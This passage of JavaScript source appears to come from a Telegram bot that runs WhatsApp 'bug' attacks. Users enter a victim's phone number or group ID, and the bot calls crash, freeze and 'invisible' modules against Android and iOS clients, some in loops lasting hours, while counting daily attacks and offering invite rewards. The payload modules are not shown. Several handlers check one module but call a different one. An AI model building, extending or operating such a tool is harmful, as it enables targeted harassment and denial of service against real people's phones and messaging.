                `📊 Today Attacks: ${totalTodayAttacks}\n👨‍💻 Developer: ${DEVELOPER.full}\n🛠️ Version: 4.0</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`
                : `<blockquote>${CE.search} <b>معلومات البوت</b>\n\n🤖 البوت: <b>${config.bot}</b>\n👤 الاسم: ${name}\n📊 الحالة: ${status}\n⏱️ مدة التشغيل: ${uptime}\n` +
                `🔥 الحد اليومي: ${dailyLimit}\n` +
                `🎁 مكافأة الدعوة: ${inviteReward}\n` +
                `📊 مهاجمين اليوم: ${todayAttacks}\n` +
                `📊 هجمات اليوم: ${totalTodayAttacks}\n👨‍💻 المطور: ${DEVELOPER.full}\n🛠️ الإصدار: 4.0</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`;
            await editOrReply(ctx, msg, { reply_markup: keyboard });
        });

        
        NOR.callbackQuery('back_main', async (ctx) => {
            await ctx.answerCallbackQuery();
            clearState(ctx.from.id);
            const userId = ctx.from.id;
            const name = ctx.from.username ? `@${ctx.from.username}` : ctx.from.first_name;
            const uptime = getRuntime();
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const keyboard = createMainKeyboard(userId, lang);
            const captionText = mainMenuCaption(name, uptime, userId, lang);
            await editOrReply(ctx, captionText, { reply_markup: keyboard });
        });

        
        NOR.on('message', async (ctx) => {
            const userId = ctx.from.id;
            const chatId = ctx.chat.id.toString();
            const state = getState(userId);
            if (!state) return;

            const db = getDB();
            const lang = db.lang[userId] || 'ar';

            switch (state.action) {
                
                case 'enter_crash_target': {
                    const targetNum = ctx.message.text;
                    if (!targetNum) { await ctx.reply('❌'); return; }
                    state.data.target = targetNum;
                    state.action = 'enter_crash_duration';
                    const kb = createCancelKeyboard(lang);
                    const msg = lang === 'en'
                        ? `<blockquote>${CE.satellite} Target: <code>${targetNum}</code>\n\nNow send the duration in hours.\nExample: <code>1</code></blockquote>`
                        : `<blockquote>${CE.satellite} الهدف: <code>${targetNum}</code>\n\nالآن أرسل المدة بالساعات.\nمثال: <code>1</code></blockquote>`;
                    await ctx.reply(msg, { reply_markup: kb, parse_mode: 'HTML' });
                    break;
                }
                
                case 'enter_crash_duration': {
                    const duration = ctx.message.text;
                    const targetNum = state.data.target;
                    clearState(userId);
                    const targetJid = `${targetNum.replace(/[^0-9]/g, '')}@s.whatsapp.net`;
                    const session = GetSessionForUser(userId, chatId);
                    if (session.error) { await ctx.reply(session.error); return; }
                    const client = session.sock;
                    try {
                        const [exists] = await client.onWhatsApp(targetJid);
                        if (!exists) { await ctx.reply(lang === 'en' ? '❌ Not on WhatsApp' : '❌ ليس على واتساب'); return; }
                        log('command', ctx.from.first_name, `Crash on ${targetNum.replace(/[^0-9]/g,'')}`);
                        incrementDailyAttack(userId);
                        const notifMsg = await replyWithPhotoRaw(ctx, LoveLogo,
                            { caption: BvgNORLove(targetNum.replace(/[^0-9]/g,''), lang) + `\n\n👨‍💻 ${DEVELOPER.full}`, parse_mode: 'HTML' }
                        );
                        const hours = parseInt(duration) || 1;
                        const endTime = Date.now() + hours * 60 * 60 * 1000;
                        const delayMs = 500;
                        while (Date.now() < endTime) {
                            await CallLogic.CallCrash(client, targetJid);
                            await new Promise(res => setTimeout(res, delayMs));
                        }
                        const doneMsg = lang === 'en'
                            ? `✅ <b>Finished targeting</b> ${targetNum}\n⏱️ ${hours} hour(s)`
                            : `✅ <b>تم الانتهاء</b> ${targetNum}\n⏱️ ${hours} ساعة`;
                        try { await ctx.api.raw.editMessageCaption({ chat_id: chatId, message_id: notifMsg.message_id, caption: doneMsg, parse_mode: 'HTML' }); }
                        catch { await ctx.reply(doneMsg, { parse_mode: 'HTML' }); }
                    } catch (err) {
                        await ctx.reply(`❌ ${err.message}`, { parse_mode: 'HTML' });
                    }
                    break;
                }
                
                case 'enter_crashfinity_target': {
                    const targetNum = ctx.message.text;
                    clearState(userId);
                    if (!targetNum) { await ctx.reply('❌'); return; }
                    const targetJid = `${targetNum.replace(/[^0-9]/g, '')}@s.whatsapp.net`;
                    const session = GetSessionForUser(userId, chatId);
                    if (session.error) { await ctx.reply(session.error); return; }
                    const client = session.sock;
                    try {
                        const [exists] = await client.onWhatsApp(targetJid);
                        if (!exists) { await ctx.reply(lang === 'en' ? '❌ Not on WhatsApp' : '❌ ليس على واتساب'); return; }
                        log('command', ctx.from.first_name, `Crashfinity on ${targetNum}`);
                        incrementDailyAttack(userId);
                        const notifMsg = await replyWithPhotoRaw(ctx, LoveLogo,
                            { caption: BvgNORLove(targetNum.replace(/[^0-9]/g,''), lang) + `\n\n👨‍💻 ${DEVELOPER.full}`, parse_mode: 'HTML' }
                        );
                        await CrashLogic.crashfinity(client, targetJid);
                        const doneMsg = lang === 'en'
                            ? `✅ <b>Targeted</b> ${targetNum}\n📱 crashfinity`
                            : `✅ <b>تم استهداف</b> ${targetNum}\n📱 crashfinity`;
                        try { await ctx.api.raw.editMessageCaption({ chat_id: chatId, message_id: notifMsg.message_id, caption: doneMsg, parse_mode: 'HTML' }); }
                        catch { await ctx.reply(doneMsg, { parse_mode: 'HTML' }); }
                    } catch (err) { await ctx.reply(`❌ ${err.message}`, { parse_mode: 'HTML' }); }
                    break;
                }
                
                case 'enter_xbetainvis_target': {
                    const targetNum = ctx.message.text;
                    clearState(userId);
                    if (!targetNum) { await ctx.reply('❌'); return; }
                    const targetJid = `${targetNum.replace(/[^0-9]/g, '')}@s.whatsapp.net`;
                    const session = GetSessionForUser(userId, chatId);
                    if (session.error) { await ctx.reply(session.error); return; }
                    const client = session.sock;
                    try {
                        const [exists] = await client.onWhatsApp(targetJid);
                        if (!exists) { await ctx.reply(lang === 'en' ? '❌ Not on WhatsApp' : '❌ ليس على واتساب'); return; }
                        log('command', ctx.from.first_name, `xbetainvis on ${targetNum}`);
                        incrementDailyAttack(userId);
                        const notifMsg = await replyWithPhotoRaw(ctx, LoveLogo,
                            { caption: BvgNORLove(targetNum.replace(/[^0-9]/g,''), lang) + `\n\n👨‍💻 ${DEVELOPER.full}`, parse_mode: 'HTML' }
                        );
                        await xbetainvisLogic.xbetainvis(client, targetJid);
                        const doneMsg = lang === 'en'
                            ? `✅ <b>Targeted</b> ${targetNum}\n📱 xbetainvis (iOS)`
                            : `✅ <b>تم استهداف</b> ${targetNum}\n📱 xbetainvis (iOS)`;
                        try { await ctx.api.raw.editMessageCaption({ chat_id: chatId, message_id: notifMsg.message_id, caption: doneMsg, parse_mode: 'HTML' }); }
                        catch { await ctx.reply(doneMsg, { parse_mode: 'HTML' }); }
                    } catch (err) { await ctx.reply(`❌ ${err.message}`, { parse_mode: 'HTML' }); }
                    break;
                }
                
                case 'enter_xgroup_target': {
                    const targetJid = ctx.message.text;
                    
                    if (!waSessions[chatId] || waSessions[chatId].length === 0) {
                        clearState(userId);
                        await ctx.reply(lang === 'en' ? '❌ You must pair your personal number first.' : '❌ لازم تربط رقمك الشخصي الأول.');
                        return;
                    }
                    if (!targetJid || !targetJid.endsWith('@g.us')) {
                        await ctx.reply(lang === 'en' ? '❌ Invalid JID. Example: 120363xxx@g.us' : '❌ JID غير صحيح. مثال: 120363xxx@g.us');
                        return;
                    }
                    state.data.target = targetJid;
                    state.action = 'enter_xgroup_duration';
                    const kb = createCancelKeyboard(lang);
                    const msg = lang === 'en'
                        ? `<blockquote>👥 Target: <code>${targetJid}</code>\n\nSend duration in hours.\nExample: <code>1</code></blockquote>`
                        : `<blockquote>👥 الهدف: <code>${targetJid}</code>\n\nأرسل المدة بالساعات.\nمثال: <code>1</code></blockquote>`;
                    await ctx.reply(msg, { reply_markup: kb, parse_mode: 'HTML' });
                    break;
                }
                
                case 'enter_xgroup_duration': {
                    const duration = ctx.message.text;
                    const targetJid = state.data.target;
                    clearState(userId);
                    
                    if (!waSessions[chatId] || waSessions[chatId].length === 0) {
                        await ctx.reply(lang === 'en' ? '❌ You must pair your personal number first.' : '❌ لازم تربط رقمك الشخصي الأول.');
                        return;
                    }
                    const session = waSessions[chatId][Math.floor(Math.random() * waSessions[chatId].length)];
                    const client = session.sock;
                    try {
                        log('command', ctx.from.first_name, `xgroup on ${targetJid}`);
                        incrementDailyAttack(userId);
                        const notifMsg = await replyWithPhotoRaw(ctx, LoveLogo,
                            { caption: BvgNORLove(targetJid, lang) + `\n\n👨‍💻 ${DEVELOPER.full}`, parse_mode: 'HTML' }
                        );
                        const hours = parseInt(duration) || 1;
                        const endTime = Date.now() + hours * 60 * 60 * 1000;
                        const delayMs = 2000;
                        while (Date.now() < endTime) {
                            await SuperGroupBugLogic.SuperGroupBug(client, targetJid);
                            await new Promise(res => setTimeout(res, delayMs));
                        }
                        const doneMsg = lang === 'en'
                            ? `✅ <b>Finished group targeting</b> ${targetJid}\n⏱️ ${hours} hour(s)`
                            : `✅ <b>تم استهداف الجروب</b> ${targetJid}\n⏱️ ${hours} ساعة`;
                        try { await ctx.api.raw.editMessageCaption({ chat_id: chatId, message_id: notifMsg.message_id, caption: doneMsg, parse_mode: 'HTML' }); }
                        catch { await ctx.reply(doneMsg, { parse_mode: 'HTML' }); }
                    } catch (err) { await ctx.reply(`❌ ${err.message}`, { parse_mode: 'HTML' }); }
                    break;
                }
                case 'enter_crashandroid_target': {
                    const targetNum = ctx.message.text;
                    clearState(userId);
                    if (!targetNum) { await ctx.reply('❌'); return; }
                    const targetJid = `${targetNum.replace(/[^0-9]/g, '')}@s.whatsapp.net`;
                    const session = GetSessionForUser(userId, chatId);
                    if (session.error) { await ctx.reply(session.error); return; }
                    const client = session.sock;
                    try {
                        const [exists] = await client.onWhatsApp(targetJid);
                        if (!exists) { await ctx.reply(lang === 'en' ? '❌ Not on WhatsApp' : '❌ ليس على واتساب'); return; }
                        log('command', ctx.from.first_name, `Android Crash on ${targetNum}`);
                        incrementDailyAttack(userId);
                        const notifMsg = await replyWithPhotoRaw(ctx, LoveLogo,
                            { caption: BvgNORLove(targetNum.replace(/[^0-9]/g,''), lang) + `\n\n👨‍💻 ${DEVELOPER.full}`, parse_mode: 'HTML' }
                        );
                        if (CallLogic && CallLogic.callCrash) {
                            await CallLogic.callCrash(client, targetJid);
                        } else {
                            await ctx.reply(lang === 'en' ? '❌ Module not loaded yet' : '❌ الملف غير موجود بعد');
                            return;
                        }
                        const doneMsg = lang === 'en'
                            ? `✅ <b>Targeted</b> ${targetNum}\n📱 Android Crash`
                            : `✅ <b>تم استهداف</b> ${targetNum}\n📱 كراش أندرويد`;
                        try { await ctx.api.raw.editMessageCaption({ chat_id: chatId, message_id: notifMsg.message_id, caption: doneMsg, parse_mode: 'HTML' }); }
                        catch { await ctx.reply(doneMsg, { parse_mode: 'HTML' }); }
                    } catch (err) { await ctx.reply(`❌ ${err.message}`, { parse_mode: 'HTML' }); }
                    break;
                }
                case 'enter_androfreez_target': {
                    const targetNum = ctx.message.text;
                    clearState(userId);
                    if (!targetNum) { await ctx.reply('❌'); return; }
                    const targetJid = `${targetNum.replace(/[^0-9]/g, '')}@s.whatsapp.net`;
                    const session = GetSessionForUser(userId, chatId);
                    if (session.error) { await ctx.reply(session.error); return; }
                    const client = session.sock;
                    try {
                        const [exists] = await client.onWhatsApp(targetJid);
                        if (!exists) { await ctx.reply(lang === 'en' ? '❌ Not on WhatsApp' : '❌ ليس على واتساب'); return; }
                        log('command', ctx.from.first_name, `Android Freeze on ${targetNum}`);
                        incrementDailyAttack(userId);
                        const notifMsg = await replyWithPhotoRaw(ctx, LoveLogo,
                            { caption: BvgNORLove(targetNum.replace(/[^0-9]/g,''), lang) + `\n\n👨‍💻 ${DEVELOPER.full}`, parse_mode: 'HTML' }
                        );
                        if (chatFrezz0eLogic && chatFrezz0eLogic.chatFrezz0e) {
                            await chatFrezz0eLogic.chatFrezz0e(client, targetJid);
                        } else {
                            await ctx.reply(lang === 'en' ? '❌ Module not loaded yet' : '❌ الملف غير موجود بعد');
                            return;
                        }
                        const doneMsg = lang === 'en'
                            ? `✅ <b>Targeted</b> ${targetNum}\n📱 Android Freeze`
                            : `✅ <b>تم استهداف</b> ${targetNum}\n📱 تجميد أندرويد`;
                        try { await ctx.api.raw.editMessageCaption({ chat_id: chatId, message_id: notifMsg.message_id, caption: doneMsg, parse_mode: 'HTML' }); }
                        catch { await ctx.reply(doneMsg, { parse_mode: 'HTML' }); }
                    } catch (err) { await ctx.reply(`❌ ${err.message}`, { parse_mode: 'HTML' }); }
                    break;
                }
                case 'enter_xdroidinvisible_target': {
                    const targetNum = ctx.message.text;
                    clearState(userId);
                    if (!targetNum) { await ctx.reply('❌'); return; }
                    const targetJid = `${targetNum.replace(/[^0-9]/g, '')}@s.whatsapp.net`;
                    const session = GetSessionForUser(userId, chatId);
                    if (session.error) { await ctx.reply(session.error); return; }
                    const client = session.sock;
                    try {
                        const [exists] = await client.onWhatsApp(targetJid);
                        if (!exists) { await ctx.reply(lang === 'en' ? '❌ Not on WhatsApp' : '❌ ليس على واتساب'); return; }
                        log('command', ctx.from.first_name, `Android Invisible on ${targetNum}`);
                        incrementDailyAttack(userId);
                        const notifMsg = await replyWithPhotoRaw(ctx, LoveLogo,
                            { caption: BvgNORLove(targetNum.replace(/[^0-9]/g,''), lang) + `\n\n👨‍💻 ${DEVELOPER.full}`, parse_mode: 'HTML' }
                        );
                        if (nullForceLogic && nullForceLogic.nullForce) {
                            await nullForceLogic.nullForce(client, targetJid);
                        } else {
                            await ctx.reply(lang === 'en' ? '❌ Module not loaded yet' : '❌ الملف غير موجود بعد');
                            return;
                        }
                        const doneMsg = lang === 'en'
                            ? `✅ <b>Targeted</b> ${targetNum}\n📱 Android Invisible`
                            : `✅ <b>تم استهداف</b> ${targetNum}\n📱 أندرويد مخفي`;
                        try { await ctx.api.raw.editMessageCaption({ chat_id: chatId, message_id: notifMsg.message_id, caption: doneMsg, parse_mode: 'HTML' }); }
                        catch { await ctx.reply(doneMsg, { parse_mode: 'HTML' }); }
                    } catch (err) { await ctx.reply(`❌ ${err.message}`, { parse_mode: 'HTML' }); }
                    break;
                }
                case 'enter_xblackdelay_target': {
                    const targetNum = ctx.message.text;
                    clearState(userId);
                    if (!targetNum) { await ctx.reply('❌'); return; }
                    const targetJid = `${targetNum.replace(/[^0-9]/g, '')}@s.whatsapp.net`;
                    const session = GetSessionForUser(userId, chatId);
                    if (session.error) { await ctx.reply(session.error); return; }
                    const client = session.sock;
                    try {
                        const [exists] = await client.onWhatsApp(targetJid);
                        if (!exists) { await ctx.reply(lang === 'en' ? '❌ Not on WhatsApp' : '❌ ليس على واتساب'); return; }
                        log('command', ctx.from.first_name, `Black Delay on ${targetNum}`);
                        incrementDailyAttack(userId);
                        const notifMsg = await replyWithPhotoRaw(ctx, LoveLogo,
                            { caption: BvgNORLove(targetNum.replace(/[^0-9]/g,''), lang) + `\n\n👨‍💻 ${DEVELOPER.full}`, parse_mode: 'HTML' }
                        );
                        if (protocolbug7Logic && protocolbug7Logic.protocolbug7) {
                            await foxdelaybetaLogic.foxdelaybeta(client, targetJid);
                        } else {
                            await ctx.reply(lang === 'en' ? '❌ Module not loaded yet' : '❌ الملف غير موجود بعد');
                            return;
                        }
                        const doneMsg = lang === 'en'
                            ? `✅ <b>Targeted</b> ${targetNum}\n📱 Black Delay`
                            : `✅ <b>تم استهداف</b> ${targetNum}\n📱 ديلاي أسود`;
                        try { await ctx.api.raw.editMessageCaption({ chat_id: chatId, message_id: notifMsg.message_id, caption: doneMsg, parse_mode: 'HTML' }); }
                        catch { await ctx.reply(doneMsg, { parse_mode: 'HTML' }); }
                    } catch (err) { await ctx.reply(`❌ ${err.message}`, { parse_mode: 'HTML' }); }
                    break;
                }
                case 'enter_betakill_target': {
                    const targetNum = ctx.message.text;
                    clearState(userId);
                    if (!targetNum) { await ctx.reply('❌'); return; }
                    const targetJid = `${targetNum.replace(/[^0-9]/g, '')}@s.whatsapp.net`;
                    const session = GetSessionForUser(userId, chatId);
                    if (session.error) { await ctx.reply(session.error); return; }
                    const client = session.sock;
                    try {
                        const [exists] = await client.onWhatsApp(targetJid);
                        if (!exists) { await ctx.reply(lang === 'en' ? '❌ Not on WhatsApp' : '❌ ليس على واتساب'); return; }
                        log('command', ctx.from.first_name, `Beta Kill on ${targetNum}`);
                        incrementDailyAttack(userId);
                        const notifMsg = await replyWithPhotoRaw(ctx, LoveLogo,
                            { caption: BvgNORLove(targetNum.replace(/[^0-9]/g,''), lang) + `\n\n👨‍💻 ${DEVELOPER.full}`, parse_mode: 'HTML' }
                        );
                        if (foxBetaAILogic && foxBetaAILogic.foxBetaAI) {
                            await VnXDelayHarrdLogic.VnXDelayHarrd(client, targetJid);
                        } else {
                            await ctx.reply(lang === 'en' ? '❌ Module not loaded yet' : '❌ الملف غير موجود بعد');
                            return;
                        }
                        const doneMsg = lang === 'en'
                            ? `✅ <b>Targeted</b> ${targetNum}\n📱 Beta Kill`
                            : `✅ <b>تم استهداف</b> ${targetNum}\n📱 بيتا كيل`;
                        try { await ctx.api.raw.editMessageCaption({ chat_id: chatId, message_id: notifMsg.message_id, caption: doneMsg, parse_mode: 'HTML' }); }
                        catch { await ctx.reply(doneMsg, { parse_mode: 'HTML' }); }
                    } catch (err) { await ctx.reply(`❌ ${err.message}`, { parse_mode: 'HTML' }); }
                    break;
                }
                case 'enter_iosinvis_target': {
                    const targetNum = ctx.message.text;
                    clearState(userId);
                    if (!targetNum) { await ctx.reply('❌'); return; }
                    const targetJid = `${targetNum.replace(/[^0-9]/g, '')}@s.whatsapp.net`;
                    const session = GetSessionForUser(userId, chatId);
                    if (session.error) { await ctx.reply(session.error); return; }
                    const client = session.sock;
                    try {
                        const [exists] = await client.onWhatsApp(targetJid);
                        if (!exists) { await ctx.reply(lang === 'en' ? '❌ Not on WhatsApp' : '❌ ليس على واتساب'); return; }
                        log('command', ctx.from.first_name, `iOS Invisible on ${targetNum}`);
                        incrementDailyAttack(userId);
                        const notifMsg = await replyWithPhotoRaw(ctx, LoveLogo,
                            { caption: BvgNORLove(targetNum.replace(/[^0-9]/g,''), lang) + `\n\n👨‍💻 ${DEVELOPER.full}`, parse_mode: 'HTML' }
                        );
                        if (invsNewIosLogic && invsNewIosLogic.invsNewIos) {
                            await invsNewIosLogic.invsNewIos(client, targetJid);
                        } else {
                            await ctx.reply(lang === 'en' ? '❌ Module not loaded yet' : '❌ الملف غير موجود بعد');
                            return;
                        }
                        const doneMsg = lang === 'en'
                            ? `✅ <b>Targeted</b> ${targetNum}\n📱 iOS Invisible`
                            : `✅ <b>تم استهداف</b> ${targetNum}\n📱 iOS مخفي`;
                        try { await ctx.api.raw.editMessageCaption({ chat_id: chatId, message_id: notifMsg.message_id, caption: doneMsg, parse_mode: 'HTML' }); }
                        catch { await ctx.reply(doneMsg, { parse_mode: 'HTML' }); }
                    } catch (err) { await ctx.reply(`❌ ${err.message}`, { parse_mode: 'HTML' }); }
                    break;
                }
                case 'enter_iosbrutality_target': {
                    const targetNum = ctx.message.text;
                    clearState(userId);
                    if (!targetNum) { await ctx.reply('❌'); return; }
                    const targetJid = `${targetNum.replace(/[^0-9]/g, '')}@s.whatsapp.net`;
                    const session = GetSessionForUser(userId, chatId);
                    if (session.error) { await ctx.reply(session.error); return; }
                    const client = session.sock;
                    try {
                        const [exists] = await client.onWhatsApp(targetJid);
                        if (!exists) { await ctx.reply(lang === 'en' ? '❌ Not on WhatsApp' : '❌ ليس على واتساب'); return; }
                        log('command', ctx.from.first_name, `iOS Brutality on ${targetNum}`);
                        incrementDailyAttack(userId);
                        const notifMsg = await replyWithPhotoRaw(ctx, LoveLogo,
                            { caption: BvgNORLove(targetNum.replace(/[^0-9]/g,''), lang) + `\n\n👨‍💻 ${DEVELOPER.full}`, parse_mode: 'HTML' }
                        );
                        if (invsNewIosLogic && invsNewIosLogic.invsNewIos) {
                            await ios26Logic.ios26(client, targetJid);
                        } else {
                            await ctx.reply(lang === 'en' ? '❌ Module not loaded yet' : '❌ الملف غير موجود بعد');
                            return;
                        }
                        const doneMsg = lang === 'en'
                            ? `✅ <b>Targeted</b> ${targetNum}\n📱 iOS Brutality`
                            : `✅ <b>تم استهداف</b> ${targetNum}\n📱 iOS برتاليتي`;
                        try { await ctx.api.raw.editMessageCaption({ chat_id: chatId, message_id: notifMsg.message_id, caption: doneMsg, parse_mode: 'HTML' }); }
                        catch { await ctx.reply(doneMsg, { parse_mode: 'HTML' }); }
                    } catch (err) { await ctx.reply(`❌ ${err.message}`, { parse_mode: 'HTML' }); }
                    break;
                }
                case 'enter_freezeios_target': {
                    const targetNum = ctx.message.text;
                    clearState(userId);
                    if (!targetNum) { await ctx.reply('❌'); return; }
                    const targetJid = `${targetNum.replace(/[^0-9]/g, '')}@s.whatsapp.net`;
                    const session = GetSessionForUser(userId, chatId);
                    if (session.error) { await ctx.reply(session.error); return; }
                    const client = session.sock;
                    try {
                        const [exists] = await client.onWhatsApp(targetJid);
                        if (!exists) { await ctx.reply(lang === 'en' ? '❌ Not on WhatsApp' : '❌ ليس على واتساب'); return; }
                        log('command', ctx.from.first_name, `iOS Freeze on ${targetNum}`);
                        incrementDailyAttack(userId);
                        const notifMsg = await replyWithPhotoRaw(ctx, LoveLogo,
                            { caption: BvgNORLove(targetNum.replace(/[^0-9]/g,''), lang) + `\n\n👨‍💻 ${DEVELOPER.full}`, parse_mode: 'HTML' }
                        );
                        if (freezeIosLogic && freezeIosLogic.freezeIos) {
                            await freezeIosLogic.freezeIos(client, targetJid);
                        } else {
                            await ctx.reply(lang === 'en' ? '❌ Module not loaded yet' : '❌ الملف غير موجود بعد');
                            return;
                        }
                        const doneMsg = lang === 'en'
                            ? `✅ <b>Targeted</b> ${targetNum}\n📱 iOS Freeze`
                            : `✅ <b>تم استهداف</b> ${targetNum}\n📱 تجميد iOS`;
                        try { await ctx.api.raw.editMessageCaption({ chat_id: chatId, message_id: notifMsg.message_id, caption: doneMsg, parse_mode: 'HTML' }); }
                        catch { await ctx.reply(doneMsg, { parse_mode: 'HTML' }); }
                    } catch (err) { await ctx.reply(`❌ ${err.message}`, { parse_mode: 'HTML' }); }
                    break;
                }
                case 'enter_xsiphon_target': {
                    const targetNum = ctx.message.text;
                    clearState(userId);
                    if (!targetNum) { await ctx.reply('❌'); return; }
                    const targetJid = `${targetNum.replace(/[^0-9]/g, '')}@s.whatsapp.net`;
                    const session = GetSessionForUser(userId, chatId);
                    if (session.error) { await ctx.reply(session.error); return; }
                    const client = session.sock;
                    try {
                        const [exists] = await client.onWhatsApp(targetJid);
                        if (!exists) { await ctx.reply(lang === 'en' ? '❌ Not on WhatsApp' : '❌ ليس على واتساب'); return; }
                        log('command', ctx.from.first_name, `iOS Siphon on ${targetNum}`);
                        incrementDailyAttack(userId);
                        const notifMsg = await replyWithPhotoRaw(ctx, LoveLogo,
                            { caption: BvgNORLove(targetNum.replace(/[^0-9]/g,''), lang) + `\n\n👨‍💻 ${DEVELOPER.full}`, parse_mode: 'HTML' }
                        );
                        if (foxSpamIosLogic && foxSpamIosLogic.foxSpamIos) {
                            await foxSpamIosLogic.foxSpamIos(client, targetJid);
                        } else {
                            await ctx.reply(lang === 'en' ? '❌ Module not loaded yet' : '❌ الملف غير موجود بعد');
                            return;
                        }
                        const doneMsg = lang === 'en'
                            ? `✅ <b>Targeted</b> ${targetNum}\n📱 iOS Siphon`
                            : `✅ <b>تم استهداف</b> ${targetNum}\n📱 iOS سايفون`;
                        try { await ctx.api.raw.editMessageCaption({ chat_id: chatId, message_id: notifMsg.message_id, caption: doneMsg, parse_mode: 'HTML' }); }
                        catch { await ctx.reply(doneMsg, { parse_mode: 'HTML' }); }
                    } catch (err) { await ctx.reply(`❌ ${err.message}`, { parse_mode: 'HTML' }); }
                    break;
                }
                case 'enter_xpios_target': {
                    const targetNum = ctx.message.text;
                    clearState(userId);
                    if (!targetNum) { await ctx.reply('❌'); return; }
                    const targetJid = `${targetNum.replace(/[^0-9]/g, '')}@s.whatsapp.net`;
                    const session = GetSessionForUser(userId, chatId);
                    if (session.error) { await ctx.reply(session.error); return; }
                    const client = session.sock;
                    try {
                        const [exists] = await client.onWhatsApp(targetJid);
                        if (!exists) { await ctx.reply(lang === 'en' ? '❌ Not on WhatsApp' : '❌ ليس على واتساب'); return; }
                        log('command', ctx.from.first_name, `iOS Crash on ${targetNum}`);
                        incrementDailyAttack(userId);
                        const notifMsg = await replyWithPhotoRaw(ctx, LoveLogo,
                            { caption: BvgNORLove(targetNum.replace(/[^0-9]/g,''), lang) + `\n\n👨‍💻 ${DEVELOPER.full}`, parse_mode: 'HTML' }
                        );
                        if (crashOneHitxV2Logic && crashOneHitxV2Logic.crashOneHitxV2) {
                            await crashOneHitxV2Logic.crashOneHitxV2(client, targetJid);
                        } else {
                            await ctx.reply(lang === 'en' ? '❌ Module not loaded yet' : '❌ الملف غير موجود بعد');
                            return;
                        }
                        const doneMsg = lang === 'en'
                            ? `✅ <b>Targeted</b> ${targetNum}\n📱 iOS Crash`
                            : `✅ <b>تم استهداف</b> ${targetNum}\n📱 كراش iOS`;
                        try { await ctx.api.raw.editMessageCaption({ chat_id: chatId, message_id: notifMsg.message_id, caption: doneMsg, parse_mode: 'HTML' }); }
                        catch { await ctx.reply(doneMsg, { parse_mode: 'HTML' }); }
                    } catch (err) { await ctx.reply(`❌ ${err.message}`, { parse_mode: 'HTML' }); }
                    break;
                }
                case 'enter_xxioss_target': {
                    const targetNum = ctx.message.text;
                    clearState(userId);
                    if (!targetNum) { await ctx.reply('❌'); return; }
                    const targetJid = `${targetNum.replace(/[^0-9]/g, '')}@s.whatsapp.net`;
                    const session = GetSessionForUser(userId, chatId);
                    if (session.error) { await ctx.reply(session.error); return; }
                    const client = session.sock;
                    try {
                        const [exists] = await client.onWhatsApp(targetJid);
                        if (!exists) { await ctx.reply(lang === 'en' ? '❌ Not on WhatsApp' : '❌ ليس على واتساب'); return; }
                        log('command', ctx.from.first_name, `iOS Hidden on ${targetNum}`);
                        incrementDailyAttack(userId);
                        const notifMsg = await replyWithPhotoRaw(ctx, LoveLogo,
                            { caption: BvgNORLove(targetNum.replace(/[^0-9]/g,''), lang) + `\n\n👨‍💻 ${DEVELOPER.full}`, parse_mode: 'HTML' }
                        );
                        if (foxIosInviLogic && foxIosInviLogic.foxIosInvi) {
                            await foxIosInviLogic.foxIosInvi(client, targetJid);
                        } else {
                            await ctx.reply(lang === 'en' ? '❌ Module not loaded yet' : '❌ الملف غير موجود بعد');
                            return;
                        }
                        const doneMsg = lang === 'en'
                            ? `✅ <b>Targeted</b> ${targetNum}\n📱 iOS Hidden`
                            : `✅ <b>تم استهداف</b> ${targetNum}\n📱 iOS خفي`;
                        try { await ctx.api.raw.editMessageCaption({ chat_id: chatId, message_id: notifMsg.message_id, caption: doneMsg, parse_mode: 'HTML' }); }
                        catch { await ctx.reply(doneMsg, { parse_mode: 'HTML' }); }
                    } catch (err) { await ctx.reply(`❌ ${err.message}`, { parse_mode: 'HTML' }); }
                    break;
                }
                case 'enter_xinvisiblekill_target': {
                    const targetNum = ctx.message.text;
                    clearState(userId);
                    if (!targetNum) { await ctx.reply('❌'); return; }
                    const targetJid = `${targetNum.replace(/[^0-9]/g, '')}@s.whatsapp.net`;
                    const session = GetSessionForUser(userId, chatId);
                    if (session.error) { await ctx.reply(session.error); return; }
                    const client = session.sock;
                    try {
                        const [exists] = await client.onWhatsApp(targetJid);
                        if (!exists) { await ctx.reply(lang === 'en' ? '❌ Not on WhatsApp' : '❌ ليس على واتساب'); return; }
                        log('command', ctx.from.first_name, `Invisible Kill on ${targetNum}`);
                        incrementDailyAttack(userId);
                        const notifMsg = await replyWithPhotoRaw(ctx, LoveLogo,
                            { caption: BvgNORLove(targetNum.replace(/[^0-9]/g,''), lang) + `\n\n👨‍💻 ${DEVELOPER.full}`, parse_mode: 'HTML' }
                        );
                        if (xinvikillLogic && xinvikillLogic.xinvikill) {
                            await IosfoxkillLogic.Iosfoxkill(client, targetJid);
                        } else {
                            await ctx.reply(lang === 'en' ? '❌ Module not loaded yet' : '❌ الملف غير موجود بعد');
                            return;
                        }
                        const doneMsg = lang === 'en'
                            ? `✅ <b>Targeted</b> ${targetNum}\n📱 Invisible Kill`
                            : `✅ <b>تم استهداف</b> ${targetNum}\n📱 كيل مخفي`;
                        try { await ctx.api.raw.editMessageCaption({ chat_id: chatId, message_id: notifMsg.message_id, caption: doneMsg, parse_mode: 'HTML' }); }
                        catch { await ctx.reply(doneMsg, { parse_mode: 'HTML' }); }
                    } catch (err) { await ctx.reply(`❌ ${err.message}`, { parse_mode: 'HTML' }); }
                    break;
                }
                case 'enter_crashkill_target': {
                    const targetNum = ctx.message.text;
                    clearState(userId);
                    if (!targetNum) { await ctx.reply('❌'); return; }
                    const targetJid = `${targetNum.replace(/[^0-9]/g, '')}@s.whatsapp.net`;
                    const session = GetSessionForUser(userId, chatId);
                    if (session.error) { await ctx.reply(session.error); return; }
                    const client = session.sock;
                    try {
                        const [exists] = await client.onWhatsApp(targetJid);
                        if (!exists) { await ctx.reply(lang === 'en' ? '❌ Not on WhatsApp' : '❌ ليس على واتساب'); return; }
                        log('command', ctx.from.first_name, `Crash on ${targetNum}`);
                        incrementDailyAttack(userId);
                        const notifMsg = await replyWithPhotoRaw(ctx, LoveLogo,
                            { caption: BvgNORLove(targetNum.replace(/[^0-9]/g,''), lang) + `\n\n👨‍💻 ${DEVELOPER.full}`, parse_mode: 'HTML' }
                        );
                        if (callCrashLogic && callCrashLogic.callCrash) {
                            await callCrashLogic.callCrash(client, targetJid);
                        } else {
                            await ctx.reply(lang === 'en' ? '❌ Module not loaded yet' : '❌ الملف غير موجود بعد');
                            return;
                        }
                        const doneMsg = lang === 'en'
                            ? `✅ <b>Targeted</b> ${targetNum}\n📱 Crash`
